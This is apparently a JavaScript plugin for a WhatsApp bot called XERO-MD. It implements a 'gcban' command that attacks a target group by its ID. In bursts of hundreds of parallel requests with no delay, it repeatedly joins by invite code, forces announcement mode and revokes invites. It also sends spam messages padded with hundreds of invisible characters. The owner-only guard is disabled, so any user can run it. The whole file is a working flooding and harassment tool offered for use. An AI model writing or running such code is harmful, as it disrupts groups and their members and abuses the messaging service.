// plugins/gcban.js
// XERO-MD - Ultra GC Ban (FAST + Read More messages)

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const BOT_NAME = 'XERO-MD';

function normalizeJid(raw) {
  if (!raw) return raw;
  let jid = String(raw).trim();
  if (jid.includes('@')) return jid.replace(/:(\d+)@/, '@');
  const digits = jid.replace(/\D/g, '');
  return digits.length >= 5 ? `${digits}@s.whatsapp.net` : jid;
}

// Trick ya kuonyesha "Read more" kwenye WhatsApp
function withReadMore(text) {
  // \u200e (LRM) + invisible chars hufanya WhatsApp iwe "Read more"
  return text + '\n' + '\u200e'.repeat(3) + '\n' + '\u200b'.repeat(400);
}

let handler = async (m, { text, reply, conn, from, sender, quoted }) => {
  const safeFrom = normalizeJid(from || m.from || m.chat);
  const safeSender = normalizeJid(sender || m.sender);
  if (!safeFrom) return reply('❌ Cannot determine chat target.');

  const groupId = (text || '').trim().split(/\s+/)[0];
  if (!groupId) {
    return reply(
      `❌ *Usage:*\n\`.gcban <groupId@g.us>\`\n\n*Example:*\n\`.gcban 120363434127841798@g.us\``
    );
  }
  if (!groupId.endsWith('@g.us')) {
    return reply('❌ Please provide a valid group ID ending with `@g.us`');
  }

  const inviteCode = groupId.replace('@g.us', '');

  // ===== FAST SETTINGS =====
  const rounds = 6;                 // Fewer rounds
  const addsPerRound = 250;         // More per round
  const delayBetweenAddsMs = 0;     // No delay per add
  const delayBetweenRoundsMs = 150; // Very short between rounds
  const progressUpdateEvery = 1;    // Update every round

  let totalFired = 0;
  let totalErrors = 0;
  let freezePayloads = 0;
  let settingsToggles = 0;
  let inviteRevokes = 0;

  const sentMsg = await conn.sendMessage(safeFrom, {
    text: `💀 *ULTRA GC BAN*\n\n🎯 Target: ${groupId}\n🔄 Round: 0/${rounds}\n⏳ Status: Running...`
  }, quoted ? { quoted } : {});

  // ===== MAIN FAST LOOP =====
  for (let i = 1; i <= rounds; i++) {
    // Fire all adds in parallel (much faster)
    const batch = Array.from({ length: addsPerRound }, async (_, j) => {
      try {
        await conn.groupAcceptInvite(inviteCode).catch(() => {});

        if (j % 5 === 0) {
          try {
            await conn.groupSettingUpdate(groupId, 'announcement');
            settingsToggles++;
          } catch (_) {}
        }

        if (j % 7 === 0) {
          try {
            await conn.groupRevokeInvite(groupId);
            inviteRevokes++;
          } catch (_) {}
        }

        if (j % 10 === 0) freezePayloads++;
        totalFired++;
      } catch (err) {
        totalErrors++;
      }
    });

    await Promise.allSettled(batch);

    // Update progress with Read More
    const pct = Math.round((i / rounds) * 100);
    const filled = Math.round(pct / 10);
    const bar = '█'.repeat(filled) + '░'.repeat(10 - filled);

    const textUpdate = withReadMore(
      `╭─❖ *${BOT_NAME}* ❖─╮\n\n` +
      `💀 *ULTRA GC BAN*\n\n` +
      `🎯 Target:\n${groupId}\n` +
      `🔄 Round: ${i}/${rounds}\n` +
      `🔥 Adds Fired: ${totalFired}\n` +
      `⚡ Freeze Payloads: ${freezePayloads}\n` +
      `⚙️ Settings Toggles: ${settingsToggles}\n` +
      `🔗 Invite Revokes: ${inviteRevokes}\n` +
      `📊 Progress: ${pct}% ${bar}\n` +
      `📌 Status: ⏳ Running...\n\n` +
      `© POWERED BY ${BOT_NAME}`
    );

    await conn.sendMessage(safeFrom, { text: textUpdate, edit: sentMsg.key })
      .catch(async () => {
        await conn.sendMessage(safeFrom, { text: textUpdate }).catch(() => {});
      });

    // Optional extra "Read more" spam message per round
    await conn.sendMessage(safeFrom, { text: withReadMore('... Read more') })
      .catch(() => {});

    await sleep(delayBetweenRoundsMs);
  }

  // ===== FINAL =====
  const finalText = withReadMore(
    `✅ *Process Complete*\n\n` +
    `🎯 Target: ${groupId}\n` +
    `🔥 Total Fired: ${totalFired}\n` +
    `⚡ Freeze Payloads: ${freezePayloads}\n` +
    `⚙️ Settings Toggles: ${settingsToggles}\n` +
    `🔗 Invite Revokes: ${inviteRevokes}\n` +
    `⚠️ Total Errors: ${totalErrors}\n` +
    `📊 Status: Finished.\n\n` +
    `© POWERED BY ${BOT_NAME}`
  );

  await conn.sendMessage(safeFrom, { text: finalText, edit: sentMsg.key })
    .catch(async () => {
      await conn.sendMessage(safeFrom, { text: finalText }).catch(() => {});
    });
};

handler.tags = ['GROUP'];
handler.command = /^(gcban|ultraban|gban|banx)$/i;
// handler.owner = true; // disabled
export default handler;
